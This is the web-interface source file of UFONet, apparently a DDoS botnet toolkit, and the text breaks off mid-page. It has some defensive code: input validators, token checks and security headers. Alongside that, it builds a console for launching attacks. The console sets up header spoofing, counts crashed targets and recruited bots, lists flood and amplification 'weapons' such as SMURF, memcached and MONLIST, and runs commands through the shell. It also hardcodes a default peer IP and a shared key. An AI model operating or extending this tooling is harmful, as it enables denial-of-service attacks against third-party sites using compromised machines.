#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
#######WORKAROUND PYTHON(3) VERSIONS####################
import platform                                       
python_version = "python"+platform.python_version_tuple()[0]+"."+platform.python_version_tuple()[1] 
#######################################################

import socket, ssl, threading, re, os, time, random, base64, hmac, logging
LOG = logging.getLogger("ufonet.webgui")
import webbrowser, subprocess, json, sys, requests
_AJAX_MAP_CACHE = None
import urllib.request, urllib.error, urllib.parse
import http.client
from urllib.parse import urlparse as urlparse
from core.tools.crypter import Cipher
from time import gmtime, strftime, strptime
from decimal import Decimal
from random import shuffle
from .options import UFONetOptions
from .main import UFONet
from core.tools.abductor import Abductor
try:
    from .crypto import hmac_sha1 as _crypto_hmac_sha1, derive_keys as _crypto_derive_keys, decrypt as _crypto_decrypt
except ImportError: # launched as a plain script (python3 core/webgui.py)
    from core.crypto import hmac_sha1 as _crypto_hmac_sha1, derive_keys as _crypto_derive_keys, decrypt as _crypto_decrypt

#######SET-YOUR-BLACKHOLE-CONF-HERE###############################D
default_blackhole = '46.163.118.220' # default blackhole (turina.space)#
crypto_key = "U-NATi0n!" # default enc/dec (+moderator board) key #
###################################################################

browser_init_page = "https://swisscows.com/en" # initial webpage for ship.browser [OK! 20/08/2024]
check_ip_service1 = 'https://api.ipify.org'
check_ip_service2 = 'https://icanhazip.com'
check_ip_service3 = 'https://ifconfig.me/ip'

torrent_seed = "https://ufonet.03c8.net/ufonet/ufonet-v2.0.tar.gz.torrent" # current torrent seed [OK! 20/05/2026]

blackhole_sep = "|" # blackhole stream separator
board_msg_sep = "#!#" # board stream separator
grid_msg_sep = "#?#" # grid stream seperator
wargames_msg_sep = "#-#" # wargames stream seperator
links_msg_sep = "#L#" # links stream separator
streams_msg_sep = "#S#" # streams stream separator
games_msg_sep = "#G#" # games stream separator
globalnet_msg_sep = "#$#" # globalnet stream separator
badkeys = [";", "/"] # some bad keys

# ---------------------------------------------------------------------------
# Input validation (webgui is a command console: every GET value below ends up
# in a shell command, an HTML page, or a file write).
# ---------------------------------------------------------------------------
import html as _html
import json as _json
import re as _re

def esc(value):
    """HTML-escape a value for element/attribute contexts."""
    return _html.escape(str(value), quote=True)

def jsq(value):
    """Quote a value for a JavaScript string context (json.dumps output)."""
    return _json.dumps(str(value))

_SAFE_WORD_RE = _re.compile(r"^[A-Za-z0-9 .,_:@%()\[\]{}+=~^!?#*&'/-]{0,256}$")
_SAFE_DORK_RE = _re.compile(r'^[A-Za-z0-9 .,_:@%()+~^!?#*&/\'\"-]{0,512}$')
_SAFE_URL_RE = _re.compile(r"^https?://[A-Za-z0-9._~:\[\]/%?=&+-]{1,512}$")
_SAFE_HOSTPORT_RE = _re.compile(r"^[A-Za-z0-9._-]+(:\d{1,5})?$")
_SAFE_PATH_RE = _re.compile(r"^[A-Za-z0-9._~/%?=&+-]{0,256}$")

def safe_word(value):
    """A single word/URL-ish token: no quotes, backticks, $, |, ;, <, >, newline."""
    return bool(_SAFE_WORD_RE.match(str(value)))

def safe_dork(value):
    """A search-engine dork: printable, quotes allowed, no shell metacharacters."""
    return bool(_SAFE_DORK_RE.match(str(value)))

def safe_target(value):
    """An attack/inspect/abduct target: http(s) URL syntax only."""
    return bool(_SAFE_URL_RE.match(str(value)))

def safe_hostport(value):
    """A host[:port] (blackhole peers, sync sources)."""
    return bool(_SAFE_HOSTPORT_RE.match(str(value)))

def safe_int(value, lo=1, hi=100000):
    try:
        return lo <= int(str(value)) <= hi
    except (TypeError, ValueError):
        return False

# per-parameter validators. Anything listed here is checked before use; a
# value that fails is DROPPED (never passed to a command or a page).
PARAM_VALIDATORS = {
    "target": safe_target, "wargames_target": safe_target, "link_url": safe_target,
    "path": lambda v: bool(_SAFE_PATH_RE.match(str(v))) and ".." not in str(v),
    "rounds": lambda v: safe_int(v), "supply_botnet": lambda v: safe_int(v),
    "blackhole": safe_hostport, "dork": safe_dork, "s_engine": safe_word,
    "exclude_engines": safe_word, "filter": safe_word,
    "globalnet_deckey": safe_word, "profile_nick": safe_word, "grid_nick": safe_word,
    "grid_contact": safe_word, "rproxy": safe_hostport, "ruseragent": safe_word,
    "rreferer": safe_word, "rhost": safe_word, "rtimeout": lambda v: safe_int(v, 1, 600),
    "rretries": lambda v: safe_int(v, 0, 100), "rdelay": lambda v: safe_int(v, 0, 600),
    "rthreads": lambda v: safe_int(v, 1, 5000),
    "key": safe_word,
}
_PARAM_SOURCE_SUFFIX = "_source"

def validate_params(params):
    """Drop every value that fails its validator; return the cleaned dict.

    This is the single choke point that keeps request values out of shell
    commands (C1/C2): a target/proxy/UA/dork carrying quotes, `$()`, backticks,
    `|`, `;` or a newline never reaches a command template.
    """
    clean = {}
    for key, value in (params or {}).items():
        if key.endswith(_PARAM_SOURCE_SUFFIX):
            # M1: a sync/refresh source is dialled as http://<value>; refuse
            # loopback/private/link-local/metadata hosts (the GUI fetching
            # itself or the operator's router console is never intended).
            def check(v, _k=key):
                if not safe_hostport(v):
                    return False
                from core.p2p.guard import url_is_allowed
                ok, _why = url_is_allowed("http://" + str(v), allow_private=False)
                return ok
        else:
            check = PARAM_VALIDATORS.get(key)
        if check is not None and not check(value):
            logging.getLogger("ufonet.webgui").warning(
                "Dropping unsafe GUI parameter %s=%r", key, str(value)[:80])
            continue
        clean[key] = value
    return clean

_STATIC_ROOTS = ("core/js", "core/images", "core/maps", "core/markers")

def safe_static_path(page):
    """Resolve a GUI static path under the asset roots or return None.

    H4/C3: '../' escapes used to read any file. The realpath must stay under
    one of the four ASSET directories -- not merely under core/, or the GUI
    would serve its own source (e.g. /js/../ajaxmap.py).
    """
    try:
        target = os.path.realpath(os.path.join("core", page[1:]))
    except (OSError, ValueError, IndexError):
        return None
    for root in _STATIC_ROOTS:
        real_root = os.path.realpath(root)
        if target != real_root and target.startswith(real_root + os.sep):
            return target
    return None

host = "127.0.0.1"  # private by default; main.py honors --gui-host for the real launch
port = 9999

class ClientThread(threading.Thread):
    def __init__(self, ip, port, socket, token="", limiter=None, auth=None):
        threading.Thread.__init__(self)
        self.ip = ip
        self.port = port
        self.socket = socket
        self.pages = Pages()
        self.auth = auth
        # When the operator sets --gui-token, the web interface -- which can
        # run commands from a request -- requires it. Over I2P/Tor the port is
        # reachable by whoever learns the destination, so an unauthenticated
        # GUI is an open attack console.
        self.token = token or ""
        self.limiter = limiter

    def _deny(self, code, html):
        try:
            out = "HTTP/1.0 %s\r\n" % code
            out += "Content-Type: text/plain\r\n\r\n"
            out += "%s" % html
            self.socket.send(out.encode('utf-8'))
        except (OSError, socket.error, ssl.SSLError):
            pass
        finally:
            try:
                self.socket.close()
            except (OSError, socket.error):
                pass

    def _authorized(self, req):
        """Bearer header or ?token= query parameter, EXACT and constant-time.

        H1: this used to be a substring search over the whole raw request, so
        'Bearer tokX', '?token=tok-extra' and even 'Referer: ...token=tok'
        authenticated. The value is now extracted from the actual header or
        query parameter and compared with hmac.compare_digest.
        """
        probe = req.decode('latin-1', 'replace') if isinstance(req, bytes) else req
        for line in probe.split("\r\n"):
            low = line.lower()
            if low.startswith("authorization:"):
                value = line.split(":", 1)[1].strip()
                if value[:7].lower() == "bearer ":
                    value = value[7:].strip()
                if value and hmac.compare_digest(value, self.token):
                    return True
        query = probe.split(" ", 2)
        if len(query) > 1 and "?" in query[1]:
            for pair in query[1].split("?", 1)[1].split("&"):
                key, sep, value = pair.partition("=")
                if sep and key == "token":
                    try:
                        value = urllib.parse.unquote(value)
                    except Exception:
                        pass
                    if value and hmac.compare_digest(value, self.token):
                        return True
        return False

    def _read_request(self, cap=131072):
        """Read the request, including a Content-Length POST body if present.

        The login/setup forms POST their fields, and a single recv() is not
        guaranteed to deliver the whole body -- so when the headers declare a
        Content-Length that has not fully arrived, keep reading until it does.

        It must NOT block waiting for the ``\\r\\n\\r\\n`` terminator: a minimal
        client may send an unterminated request and then wait for the response
        (deadlocking a strict reader against itself). If the first read has no
        terminator we proceed with what arrived, exactly as the old single
        recv() did. A socket timeout backstops every read so a silent or slow
        client can never wedge a worker thread."""
        try:
            self.socket.settimeout(20)
        except (OSError, socket.error, AttributeError):
            pass  # AttributeError: a mock socket without settimeout (tests)
        try:
            data = self.socket.recv(8192)
        except (OSError, socket.error, ssl.SSLError):
            return b""
        if not data:
            return b""
        head, sep, body = data.partition(b"\r\n\r\n")
        if not sep:
            return data  # headers not terminated in the first read: use as-is
        length = 0
        for line in head.split(b"\r\n"):
            if line[:15].lower() == b"content-length:":
                try:
                    length = int(line.split(b":", 1)[1].strip())
                except (ValueError, IndexError):
                    length = 0
                break
        length = max(0, min(length, cap))
        while len(body) < length and len(data) < cap:
            try:
                more = self.socket.recv(8192)
            except (OSError, socket.error, ssl.SSLError):
                break
            if not more:
                break
            data += more
            body += more
        return data

    def run(self):
        if self.limiter is not None and not self.limiter.allow("gui", str(self.ip)):
            self._deny("429 Too Many Requests",
                       "[AI] Rate limited: too many GUI requests from your address.\n")
            return
        req = self._read_request()
        if self.auth is not None:
            # GuiAuth decides: a valid session / token / --gui-no-auth pass
            # (returns None); otherwise it returns the login, first-run setup,
            # or 403 response to send. It gates EVERY request, so first-run
            # setup (no users yet) is no longer an open console.
            verdict = self.auth.handle(req, str(self.ip))
            if verdict is not None:
                try:
                    self.socket.send(verdict.encode("utf-8"))
                except (OSError, socket.error, ssl.SSLError):
                    pass
                finally:
                    try:
                        self.socket.close()
                    except (OSError, socket.error):
                        pass
                return
        elif self.token and not self._authorized(req):
            # no GuiAuth object (standalone webgui launch): fall back to the
            # token gate. Refused BEFORE Pages.get: an unauthenticated request
            # must never reach a page that can set res["run"] (a shell command).
            self._deny("403 Forbidden",
                       "[AI] This UFONet web interface requires --gui-token.\n")
            return
        res = self.pages.get(req)
        if res is None:
            self.socket.close()
            return
        out = "HTTP/1.0 %s\r\n" % res["code"]
        out += "Content-Type: %s\r\n" % res["ctype"]
        # XSS hardening: no MIME sniffing, no third-party resources, no inline
        # plugins/frames. Inline <script> from an injected filter value needs
        # 'unsafe-inline' to run -- this header denies it.
        out += ("X-Content-Type-Options: nosniff\r\n"
                "Content-Security-Policy: default-src 'self'; script-src 'self'; "
                "object-src 'none'; frame-ancestors 'none'; base-uri 'none'\r\n"
                "X-Frame-Options: DENY\r\n\r\n")
        out += "%s" % res["html"]
        try:
            self.socket.send(out.encode('utf-8'))
        except (OSError, socket.error, ssl.SSLError):
            # a half-sent page is not worth a traceback: retry with the
            # unencodable characters dropped (the old fallback sent the str
            # itself, which raises TypeError socket.send() cannot pickle)
            try:
                self.socket.send(out.encode('utf-8', 'replace'))
            except (OSError, socket.error, ssl.SSLError):
                pass
        self.socket.close()
        if "run" in res and len(res["run"]):
            subprocess.Popen(res["run"], shell=True)

    def _filter_rewrite(self, path, kept, original):
        """Write back a filtered list; never empty a non-empty data file.

        M2: the filter handlers used to open the file with "w" before parsing,
        so a wrong key or a missing parameter (or a crash mid-loop) left an
        EMPTY links/grid/streams/wargames file behind. The rewrite now happens
        after parsing, and a filter that would keep nothing refuses to write.
        Returns True when the file was written.
        """
        kept = [line for line in (kept or []) if line is not None]
        if not kept and original:
            LOG.warning("filter for %s kept 0 of %d lines -> leaving the file untouched",
                        path, len(original))
            return False
        try:
            with open(path, "w") as handle:
                for line in kept:
                    handle.write(line + os.linesep)
        except OSError as exc:
            LOG.warning("could not rewrite %s (%s)", path, type(exc).__name__)
            return False
        return True

class Pages():
    def file_len(self, fn):
        with open(fn) as f:
            for i, l in enumerate(f):
                pass
        return i + 1

    def html_army_map(self,target=None):
        try:
            target_js="total_zombies = "+str( int(self.file_len(self.zombies_file))+int(self.file_len(self.aliens_file))+int(self.file_len(self.droids_file))+int(self.file_len(self.ucavs_file))+int(self.file_len(self.rpcs_file))+int(self.file_len(self.ntps_file))+int(self.file_len(self.dnss_file))+int(self.file_len(self.snmps_file)) )+"\ninitMap()\n\n"
        except (OSError, ValueError, NameError):
            target_js="not any zombie available\n\n"
        if target is not None:
            target_js += "doll = new Doll('"+target+"')\n"
            target_js += "$('#ufomsg').load('/js/ajax.js?fetchdoll="+target+"')\n"
        return self.pages["/header"] + """
  <link rel="stylesheet" href="/js/style.css" />
  <link rel="stylesheet" href="/js/ajaxmap.css" />
  <link rel="stylesheet" href="/js/leaflet/leaflet.css" />
  <link rel="stylesheet" href="/js/cluster/MarkerCluster.Default.css"/>
  <link rel="stylesheet" href="/js/cluster/MarkerCluster.css"/>
  <script src="/js/leaflet/leaflet.js"></script>
  <script src="/js/cluster/leaflet.markercluster-src.js"></script>
  <script src="/js/jquery-1.10.2.min.js"></script>
  <script src="/js/rlayer-src.js"></script>
  <script src="/js/raphael.js"></script>
  <script src="/js/ufo.js"></script>
  <script src="/js/ajax.js"></script>
</head><body bgcolor="black" text="black">
  <div id="wrapper">
      <div id="map" style="width: 100%; height: 100%"></div>
  </div>
<script type="text/javascript">
window.onload = function(){
"""+target_js+"""
}
  </script>
<center>
""" + self.pages["/footer"]      

    def html_request_submit(self):
        return self.pages["/header"]+"""<script>
window.setTimeout(window.close,1234)
</script></head><body bgcolor="black" text="yellow" style="font-family:Courier, 'Courier New', monospace;" >
<center>settings updated"""+self.pages["/footer"]

    def html_requests(self):
        # read requests configuration file (json)
        try:
            with open(self.mothership_webcfg_file) as data_file:    
                data = json.load(data_file)
        except (OSError, ValueError):
            if os.path.exists(self.mothership_webcfg_file) == True:
                print('[Error] [AI] Cannot open: "core/json/webcfg.json" -> [Aborting!]\n')
                return
            else: # generate default requests configuration file
                print('[Info] [AI] Cannot found: "core/json/webcfg.json" -> [Generating!]')
                with open(self.mothership_webcfg_file, "w") as f:
                    json.dump({"rproxy": "NONE", "ruseragent": "RANDOM", "rreferer": "RANDOM", "rhost": "NONE", "rxforw": "on", "rxclient": "on", "rtimeout": "10", "rretries": "1", "rdelay": "0", "threads": "5", "rssl": "off"}, f, indent=4)
        # set values of requests configuration from json file to html form
        with open(self.mothership_webcfg_file) as data_file:
            data = json.load(data_file)
        self.agents = [] # generating available user-agents
        f = open(self.agents_file)
        agents = f.readlines()
        f.close()
        for agent in agents:
            self.agents.append(agent)
        self.user_agent = random.choice(self.agents).strip()
        self.rproxy = data["rproxy"]
        if self.rproxy == "NONE":
            self.rproxy = ""
        self.ruseragent = data["ruseragent"]
        if self.ruseragent == "RANDOM":
            self.ruseragent = self.user_agent # random user-agent
        self.rreferer = data["rreferer"]
        if self.rreferer == "RANDOM":
            self.rreferer = self.referer # random referer
        self.rhost = data["rhost"]
        if self.rhost == "NONE":
            self.rhost = ""
        self.rxforw = data["rxforw"]
        if self.rxforw == "on":
            self.rxforw_check = 'checked'
        else:
            self.rxforw_check = ''
        self.rxclient = data["rxclient"]
        if self.rxclient == "on":
            self.rxclient_check = 'checked'
        else:
            self.rxclient_check = ''
        self.rtimeout = data["rtimeout"]
        self.rretries = data["rretries"]
        self.rdelay = data["rdelay"]
        self.threads = data["threads"]
        self.rssl = data["rssl"]
        if self.rssl == "on":
            self.rssl_check = 'checked'
        else:
            self.rssl_check = ''
        return self.pages["/header"] + """
<script language="javascript"> 
function Requests() {
        var win_requests = window.open("requests","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" ><center><pre>
 <u>Configure requests:</u>
<table cellpadding="2" cellspacing="2">
<form method='GET'>
<tr>
 <td> Use proxy server:</td>
 <td> <input type="text" name="rproxy" value='"""+esc(self.rproxy)+"""'></td>
</tr>
<tr>
 <td> Use another HTTP User-Agent header:</td>
 <td> <input type="text" name="ruseragent" value='"""+esc(self.ruseragent)+"""'></td>
</tr>
<tr>
 <td> Use another HTTP Referer header:</td>
 <td> <input type="text" name="rreferer" value='"""+esc(self.rreferer)+"""'></td>
</tr>
<tr>
 <td> Use another HTTP Host header:</td>
 <td> <input type="text" name="rhost" value='"""+esc(self.rhost)+"""'></td>
</tr>
<tr>
 <td> Set your HTTP X-Forwarded-For with random IP values:</td>
 <td> <input type="checkbox" name='rxforw' """+self.rxforw_check+"""></td>
</tr>
<tr>
 <td> Set your HTTP X-Client-IP with random IP values:</td>
 <td> <input type="checkbox" name='rxclient' """+self.rxclient_check+"""></td>
</tr>
<tr>
 <td> Select your timeout:</td>
 <td> <input type="text" name="rtimeout" value='"""+str(self.rtimeout)+"""'></td>
</tr>
<tr>
 <td> Retries when the connection timeouts:</td>
 <td> <input type="text" name="rretries" value='"""+str(self.rretries)+"""'></td>
</tr>
<tr>
 <td> Delay in seconds between each HTTP request:</td>
 <td> <input type="text" name="rdelay" value='"""+str(self.rdelay)+"""'></td>
</tr>
<tr>
 <td> Number of threads:</td>
 <td> <input type="text" name="threads" value='"""+str(self.threads)+"""'></td>
</tr>
<tr>
 <td> Force usage of SSL/HTTPS requests:</td>
 <td> <input type="checkbox" name='rssl' """+self.rssl_check+"""></td>
</tr>
</table>
<hr>
<input type="hidden" name="update" value="1">
<input type="submit" value="Set!" onclick="Requests()"></pre>
</form>
""" + self.pages["/footer"]

    def html_board_profile_submit(self):
        return self.pages["/header"]+"""<script>
window.setTimeout(window.close,1234)
</script></head><body bgcolor="black" text="yellow" style="font-family:Courier, 'Courier New', monospace;" >
<center>Board profile updated. Re-enter to see changes..."""+self.pages["/footer"]

    def html_grid_profile_submit(self):
        return self.pages["/header"]+"""<script>
window.setTimeout(window.close,1234)
</script></head><body bgcolor="black" text="yellow" style="font-family:Courier, 'Courier New', monospace;" >
<center>Grid profile updated. Re-enter to see changes..."""+self.pages["/footer"]

    def profile_crew(self, icon):
        files = os.listdir("core/images/crew/")
        if icon == "NONE":
            icon = "link1"
        html_stream = ""
        html_stream += "<table cellspacing='2' cellpadding='5'><form method='GET'><tr>"
        for f in files:
            id = str(f.replace(".txt", ""))
            value = str(f.replace(".txt", ""))
            if icon == value:
                checked = " CHECKED"
            else:
                checked = ""
            crew_img = open("core/images/crew/"+value+".txt").read()
            html_stream += "<td><input type='radio' name='profile_icon' id='"+id+"' value='"+value+"'"+ checked+"><img src='data:image/png;base64,"+crew_img+"'></td>"
        html_stream += "</tr></table>"
        return html_stream

    def html_board_profile(self):
        try:
            with open(self.mothership_boardcfg_file) as data_file:    
                data = json.load(data_file)
        except (OSError, ValueError):
            if os.path.exists(self.mothership_boardcfg_file) == True:
                print('[Error] [AI] Cannot open: "core/json/boardcfg.json" -> [Aborting!]\n')
                return
            else: 
                print('[Info] [AI] Cannot found: "core/json/boardcfg.json" -> [Generating!]')
                with open(self.mothership_boardcfg_file, "w") as f:
                    json.dump({"profile_token": "NONE", "profile_icon": "NONE", "profile_nick": "Anonymous"}, f, indent=4)
                f.close()
                with open(self.mothership_boardcfg_file) as data_file:
                    data = json.load(data_file)
        self.profile_token = str(random.getrandbits(128)) # generating random token hash 
        self.profile_icon = data["profile_icon"]
        self.profile_nick = data["profile_nick"]
        self.profile_nick.encode('utf-8')
        return self.pages["/header"] + """
<script language="javascript"> 
function BoardProfile() {
        var win_board = window.open("board_profile","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" ><center><pre>
 <u>Configure profile:</u>
<table cellpadding="2" cellspacing="2">
<form method='GET'>
<tr>
 <td> <u>OPERATOR/LINK:</u></td>
 <td> """+self.profile_crew(self.profile_icon)+"""</td>
</tr>
<tr>
 <td> <u>NICKNAME:</u></td>
 <td> <input type="text" name="profile_nick" pattern=".{3,12}" required title="3 to 12 characters" value='"""+esc(self.profile_nick)+"""'></td>
</tr>
</table>
<hr>
<input type="hidden" name="update" value="1">
<input type="submit" value="Set!" onclick="BoardProfile()"></pre>
</form>
""" + self.pages["/footer"]

    def html_grid_profile(self):
        try:
            with open(self.mothership_gridcfg_file) as data_file:    
                data = json.load(data_file)
        except (OSError, ValueError):
            if os.path.exists(self.mothership_gridcfg_file) == True:
                print('[Error] [AI] Cannot open: "core/json/gridcfg.json" -> [Aborting!]\n')
                return
            else: 
                print('[Info] [AI] Cannot found: "core/json/gridcfg.json" -> [Generating!]')
                with open(self.mothership_gridcfg_file, "w") as f:
                    json.dump({"grid_token": "NONE", "grid_contact": "UNKNOWN!", "grid_nick": "Anonymous"}, f, indent=4)
                f.close()                
                with open(self.mothership_gridcfg_file) as data_file:
                    data = json.load(data_file)
        self.grid_token = str(random.getrandbits(128)) # generating random token hash 
        self.grid_contact = data["grid_contact"]
        self.grid_contact.encode('utf-8')
        self.grid_nick = data["grid_nick"]
        self.grid_nick.encode('utf-8')
        return self.pages["/header"] + """
<script language="javascript"> 
function GridProfile() {
        var win_board = window.open("grid_profile","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" ><center><pre>
 <u>Configure grid profile:</u><br>
<table cellpadding="2" cellspacing="2">
<form method='GET'>
<tr>
 <td> <u>NICKNAME:</u></td>
 <td> <input type="text" name="grid_nick" pattern=".{3,12}" required title="3 to 12 characters" value='"""+self.grid_nick+"""'></td>
</tr>
<tr>
 <td> <u>EMAIL/URL (CONTACT):</u></td>
 <td> <input type="text" name="grid_contact" pattern=".{8,120}" required title="8 to 120 characters" value='"""+self.grid_contact+"""'></td>
</tr>
</table>
<hr>
<input type="hidden" name="update" value="1">
<input type="submit" value="Set!" onclick="GridProfile()"></pre>
</form>
""" + self.pages["/footer"]

    def html_board_remove(self):
        try:
            with open(self.mothership_boardcfg_file, "w") as f:
                json.dump({"profile_token": "NONE", "profile_icon": "NONE", "profile_nick": "Anonymous"}, f, indent=4)
        except (OSError, ValueError):
            return
        return self.pages["/header"]+"""<script>
window.setTimeout(window.close,1234)
</script></head><body bgcolor="black" text="yellow" style="font-family:Courier, 'Courier New', monospace;" >
<center>Board profile updated. Re-enter to see changes..."""+self.pages["/footer"]

    def html_grid_remove(self):
        try:
            with open(self.mothership_gridcfg_file, "w") as f:
                json.dump({"grid_token": "NONE", "grid_contact": "UNKNOWN!", "grid_nick": "Anonymous"}, f, indent=4)
        except (OSError, ValueError):
            return
        return self.pages["/header"]+"""<script>
window.setTimeout(window.close,1234)
</script></head><body bgcolor="black" text="yellow" style="font-family:Courier, 'Courier New', monospace;" >
<center>Grid profile updated. Re-enter to see changes..."""+self.pages["/footer"]

    def html_stats(self):
        total_extra_attacks = int(self.aloic) + int(self.aloris) + int(self.aufosyn) + int(self.aspray) + int(self.asmurf) + int(self.axmas) + int(self.anuke) + int(self.atachyon) + int(self.amonlist) + int(self.afraggle) + int(self.asniper) + int(self.aufoack) + int(self.auforst) + int(self.adroper) + int(self.aoverlap) + int(self.apinger) + int(self.aufoudp) + int(self.amemcached) + int(self.achargen) + int(self.acldap) + int(self.assdp) + int(self.aqotd) + int(self.atftp) + int(self.awsdisco) + int(self.acoap) + int(self.amssql) + int(self.aarms) + int(self.aplex) + int(self.anetbios) + int(self.aripv1) + int(self.amiddlebox) + int(self.arapidreset) + int(self.aslowread) + int(self.agoldeneye) + int(self.afinflood)
        if self.ranking == "Rookie": # Rookie
            your_ranking = "<font color='white'>Rookie [*]</font>"
        elif self.ranking == "Mercenary": # Mercenary
            your_ranking = "<font color='cyan'>Mercenary [**]</font>"
        elif self.ranking == "Bandit": # Bandit 
            your_ranking = "<font color='blueviolet'>Bandit [***]</font>"
        elif self.ranking == "UFOmmander!": # UFOmmander!
            your_ranking = "<font color='blue'>UFOmmander! [****]</font>"
        elif self.ranking == "UFOl33t!": # UFOl33t!
            your_ranking = "<font color='red'>UFOl33t! [&#x25BC;]</font>"
        else:
            your_ranking = "<font color='yellow' size='4'>[-]</font> ( no0b! )" # no0b hacking attempt! ;-)
        return self.pages["/header"] + """<script language="javascript"> 
function Ranking() {
        var win_ranking = window.open("ranking","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Grid() {
        var win_grid = window.open("grid","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Board() {
        var win_board = window.open("board","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Links() {
        var win_links = window.open("links","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Streams() {
        var win_streams = window.open("streams","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
</script></head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center>
<table cellpadding="5" cellspacing="5"><tr>
<td><a href="javascript:alert('CR1SPR-9-AI says: This is your ship, """ + self.ranking + """... Not bad, Eeeeh!?.');"><img src='data:image/png;base64,"""+self.mothership_img+"""'></a></td><td>
<td>STATS device: <font color='green'>ON</font><br><br><button title="Review stats from other motherships and share yours with them..." onclick="Grid()">VISIT GRID!</button> <button title="Visit ranking stats..." onclick="Ranking()">VISIT RANKING!</button> <br><br> <button title="Visit board panel..." onclick="Board()">VISIT BOARD!</button> <button title="Visit data links..." onclick="Links()">VISIT LINKS!</button> <button title="Visit Streams..." onclick="Streams()">VISIT STREAMS!</button></td>
</tr></table>
<table border="0" cellpadding="5" cellspacing="10"><tr><td>
<table border="1" cellpadding="5" cellspacing="10">
<tr>
<td><b><u>Globalnet:</u></b></td></tr>
<tr>
<td>GLOBAL.RADAR (nodes):</td><td align='right'><font color='orange'><a href="/radar" target="_blank">"""+str(len(self.list_globalnet))+"""</a></font></td>
</tr>
<tr>
<td>SHIP.WARPS (nodes):</td><td align='right'><font color='orange'><a href="/blackholes" target="_blank">"""+str(len(self.list_blackholes))+"""</a></font></td>
</tr>
</table>
<br>
<table border="1" cellpadding="5" cellspacing="10"><tr>
<td><b><u>Missions:</u></b></td></tr>
<tr>
<td>Created (launched):</td><td align='right'><font color='red'>""" + str(self.amissions) + """</font></td></tr>
<tr>
<td>Attacks (completed):</td><td align='right'><font color='blue'>""" + str(self.acompleted) + """</font></td></tr>
<tr>
<td>Targets (crashed):</td><td align='right'><font color='green'>""" + str(self.tcrashed) + """</font></td></tr>
<tr>
<td>Crashing (T*100/A=C%):</td><td align='right'><font color='orange'>""" + str(round(self.mothership_acc, 2)) + """%</font></td></tr>
</table>
</td><td>
<br>
<table border="1" cellpadding="5" cellspacing="10"><tr>
<td><b><u>General:</u></b></td></tr>
<tr>
<td>Mothership ID:</td><td align='right'><font color='cyan'><b>""" + str(self.mothership_id) + """</b></font></td></tr> 
<td>Model:</td><td align='right'><font color='blue'>""" + str(self.mothership_model) + """</font></td></tr> 
<tr><td>Born:</td><td align='right'><font color='orange'>""" + str(time.ctime(os.path.getctime('ufonet'))) + """</font></td></tr>
<tr><td>Ranking:</td><td align='right'>""" + str(your_ranking) + """</td></tr>
<tr><td>Flying (times):</td><td align='right'><font color='red'><b>""" + str(self.aflying) + """</b></font></td></tr>
</table>
</td><td>
<table border="1" cellpadding="5" cellspacing="10"><tr>
<td><b><u>Botnet:</u></b></td></tr>
<tr>
<td>Total Cargo (now):</td><td align='right'><a href='javascript:runCommandX("cmd_list_army")'>"""+ self.total_botnet +"""</a></td></tr>
<tr>
<td>Scanner (new bots via dorking):</td>
<td align='right'><font color='blue'>""" + str(self.ascanner) + """</font></td></tr>
<tr>
<td>Transferred (new bots via blackholes):</td>
<td align='right'><font color='green'>""" + str(self.atransferred) + """</font></td></tr>
<tr>
<td>Max. Chargo (always): </td><td align='right'><font color='orange'>""" + str(self.amax_chargo) + """</font></td></tr>
</table>
<br>
<table border="1" cellpadding="5" cellspacing="10"><tr>
<td><b><u>Weapons (use):</u></b></td></tr>
<tr>
<td>LOIC:</td><td align='right'><font color='cyan'>""" + str(self.aloic) + """</font></td>
<td>MONLIST:</td><td align='right'><font color='cyan'>""" + str(self.amonlist) + """</font></td>
<td>LORIS:</td><td align='right'><font color='cyan'>""" + str(self.aloris) + """</font></td></tr>
<tr>
<td>UFOSYN:</td><td align='right'><font color='cyan'>""" + str(self.aufosyn) + """</font></td>
<td>FRAGGLE:</td><td align='right'><font color='cyan'>""" + str(self.afraggle) + """</font></td>
<td>SPRAY:</td><td align='right'><font color='cyan'>""" + str(self.aspray) + """</font></td></tr>
<tr>
<td>SMURF:</td><td align='right'><font color='cyan'>""" + str(self.asmurf) + """</font></td>
<td>SNIPER:</td><td align='right'><font color='cyan'>""" + str(self.asniper) + """</font></td>
<td>XMAS:</td><td align='right'><font color='cyan'>""" + str(self.axmas) + """</font></td></tr>
<tr>
<td>NUKE:</td><td align='right'><font color='cyan'>""" + str(self.anuke) + """</font></td>
<td>UFOACK:</td><td align='right'><font color='cyan'>""" + str(self.aufoack) + """</font></td>
<td>TACHYON:</td><td align='right'><font color='cyan'>""" + str(self.atachyon) + """</font></td></tr>
<tr>
<td>UFORST:</td><td align='right'><font color='cyan'>""" + str(self.auforst) + """</font></td>
<td>DROPER:</td><td align='right'><font color='cyan'>""" + str(self.adroper) + """</font></td>
<td>OVERLAP:</td><td align='right'><font color='cyan'>""" + str(self.aoverlap) + """</font></td></tr>
<tr>
